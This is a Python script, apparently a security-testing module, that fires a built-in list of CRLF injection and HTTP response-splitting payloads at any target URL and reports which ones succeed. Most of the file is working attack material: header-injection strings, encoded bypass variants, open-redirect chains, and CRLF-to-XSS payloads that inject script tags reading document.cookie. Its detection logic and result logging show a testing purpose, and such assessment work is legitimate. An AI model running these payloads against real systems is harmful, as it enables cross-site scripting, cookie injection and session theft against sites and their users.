#!/usr/bin/env python3
"""
crlf_injection_test.py

CRLF Injection / HTTP Response Splitting Testing Module
Tests various CRLF injection techniques

Includes:
- Header-based CRLF injection
- CRLF chained with Open Redirect
- CRLF Injection to XSS
- Response splitting on redirects
"""

import os
import sys
import json
import requests
from urllib.parse import urlparse, urljoin, quote
from datetime import datetime
import re

def ensure_dir(path):
    if not os.path.exists(path):
        os.makedirs(path, exist_ok=True)

# CRLF injection payloads
CRLF_PAYLOADS = {
    'basic': [
        '%0dSet-Cookie:csrf_token=xxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx;',
        '%0d%0aheader:header',
        '%0aheader:header',
        '%0dheader:header',
        '%23%0dheader:header',
        '%3f%0dheader:header',
    ],
    'encoded': [
        '/%250aheader:header',
        '/%25250aheader:header',
        '/%%0a0aheader:header',
        '/%3f%0dheader:header',
        '/%23%0dheader:header',
        '/%25%30aheader:header',
        '/%25%30%61header:header',
        '/%u000aheader:header',
    ],
    'redirect_chain': [
        '//www.google.com/%2f%2e%2e%0d%0aheader:header',
        '/www.google.com/%2e%2e%2f%0d%0aheader:header',
        '/google.com/%2F..%0d%0aheader:header',
    ],
    'twitter_specific': [
        '%E5%98%8A%E5%98%8Dheader:header',
    ],
    'crlf_to_xss': [
        '%0d%0aContent-Length:35%0d%0aX-XSS-Protection:0%0d%0a%0d%0a23%0d%0a<svg%20onload=alert(document.domain)>%0d%0a0%0d%0a/%2e%2e',
    ],
    'response_splitting_302': [
        '%0d%0aContent-Type:%20text%2fhtml%0d%0aHTTP%2f1.1%20200%20OK%0d%0aContent-Type:%20text%2fhtml%0d%0a%0d%0a%3Cscript%3Ealert(\'XSS\');%3C%2fscript%3E',
    ],
    'response_splitting_301': [
        '%2Fxxx:1%2F%0aX-XSS-Protection:0%0aContent-Type:text/html%0aContent-Length:39%0a%0a%3cscript%3ealert(document.cookie)%3c/script%3e%2F..%2F..%2F..%2F../tr',
    ],
}

def test_crlf_injection(endpoint_url, param_name, payload, session):
    """Test CRLF injection with a specific payload."""
    result = {
        'endpoint': endpoint_url,
        'param': param_name,
        'payload': payload,
        'status_code': None,
        'headers_received': {},
        'crlf_detected': False,
        'response_splitting': False,
        'error': None
    }
    
    # Build test URL
    if '?' in endpoint_url:
        test_url = f"{endpoint_url}&{param_name}={payload}"
    else:
        test_url = f"{endpoint_url}?{param_name}={payload}"
    
    try:
        resp = session.get(test_url, timeout=10, verify=False, allow_redirects=False)
        
        result['status_code'] = resp.status_code
        
        # Capture all headers
        for header_name, header_value in resp.headers.items():
            result['headers_received'][header_name] = header_value
        
        # Check for CRLF injection indicators
        # 1. Custom headers in response (might indicate injection)
        suspicious_headers = ['header', 'Set-Cookie', 'X-Custom']
        if any(h.lower() in str(resp.headers).lower() for h in suspicious_headers):
            result['crlf_detected'] = True
        
        # 2. Multiple response bodies (response splitting)
        if '\r\n\r\n' in resp.text or '\n\n' in resp.text:
            # Check if there are multiple HTTP-like responses
            if resp.text.count('HTTP/') > 1 or resp.text.count('Content-Type:') > 1:
                result['response_splitting'] = True
                result['crlf_detected'] = True
        
        # 3. Check response for injected content
        if 'header:header' in resp.text or 'Set-Cookie:' in resp.text:
            result['crlf_detected'] = True
        
        # 4. Check for XSS in response (CRLF to XSS)
        if '<script' in resp.text.lower() or 'onload=' in resp.text.lower():
            if 'X-XSS-Protection:0' in resp.text or 'X-XSS-Protection: 0' in resp.text:
                result['crlf_detected'] = True
                result['response_splitting'] = True
    
    except Exception as e:
        result['error'] = str(e)
    
    return result

def main():
    if len(sys.argv) < 2:
        print("Usage: python3 crlf_injection_test.py <BASE_URL> [endpoint] [param]")
        print("Example: python3 crlf_injection_test.py http://target.com /redirect url")
        sys.exit(1)
    
    base_url = sys.argv[1]
    if not base_url.startswith('http'):
        base_url = f"http://{base_url}"
    
    endpoint = sys.argv[2] if len(sys.argv) > 2 else base_url
    param_name = sys.argv[3] if len(sys.argv) > 3 else 'url'
    
    timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
    results_dir = f"crlf_injection_results_{timestamp}"
    ensure_dir(results_dir)
    
    print("=" * 60)
    print("CRLF Injection / HTTP Response Splitting Testing")
    print("=" * 60)
    print(f"Target: {base_url}")
    print(f"Endpoint: {endpoint}")
    print(f"Parameter: {param_name}")
    print("")
    print("[*] ADVANCED MODULE - Testing CRLF injection techniques")
    print("    Includes: header injection, response splitting, CRLF to XSS")
    print("")
    
    session = requests.Session()
    session.headers.update({
        'User-Agent': 'CRLFInjectionTest/1.0',
        'X-Candidate-Email': os.environ.get('EMAIL', 'test@example.com')
    })
    
    full_endpoint = urljoin(base_url, endpoint) if not endpoint.startswith('http') else endpoint
    
    all_results = []
    
    # Test each CRLF category
    for category, payloads in CRLF_PAYLOADS.items():
        print(f"[*] Testing {category} CRLF payloads...")
        for payload in payloads[:2]:  # Limit to 2 per category
            result = test_crlf_injection(full_endpoint, param_name, payload, session)
            result['category'] = category
            all_results.append(result)
            
            if result.get('crlf_detected'):
                print(f"  [✓] {category}: CRLF injection detected!")
            if result.get('response_splitting'):
                print(f"  [CRITICAL] {category}: Response splitting confirmed!")
    
    # Save results
    summary_path = os.path.join(results_dir, 'crlf_injection_summary.json')
    with open(summary_path, 'w') as f:
        json.dump({
            'base_url': base_url,
            'endpoint': endpoint,
            'param': param_name,
            'timestamp': timestamp,
            'total_tests': len(all_results),
            'crlf_detected': len([r for r in all_results if r.get('crlf_detected')]),
            'response_splitting': len([r for r in all_results if r.get('response_splitting')]),
            'test_results': all_results
        }, f, indent=2)
    
    print(f"\n[*] Results saved to: {summary_path}")
    print(f"\nSummary:")
    print(f"  Total tests: {len(all_results)}")
    print(f"  CRLF detected: {len([r for r in all_results if r.get('crlf_detected')])}")
    print(f"  Response splitting: {len([r for r in all_results if r.get('response_splitting')])}")

if __name__ == "__main__":
    main()



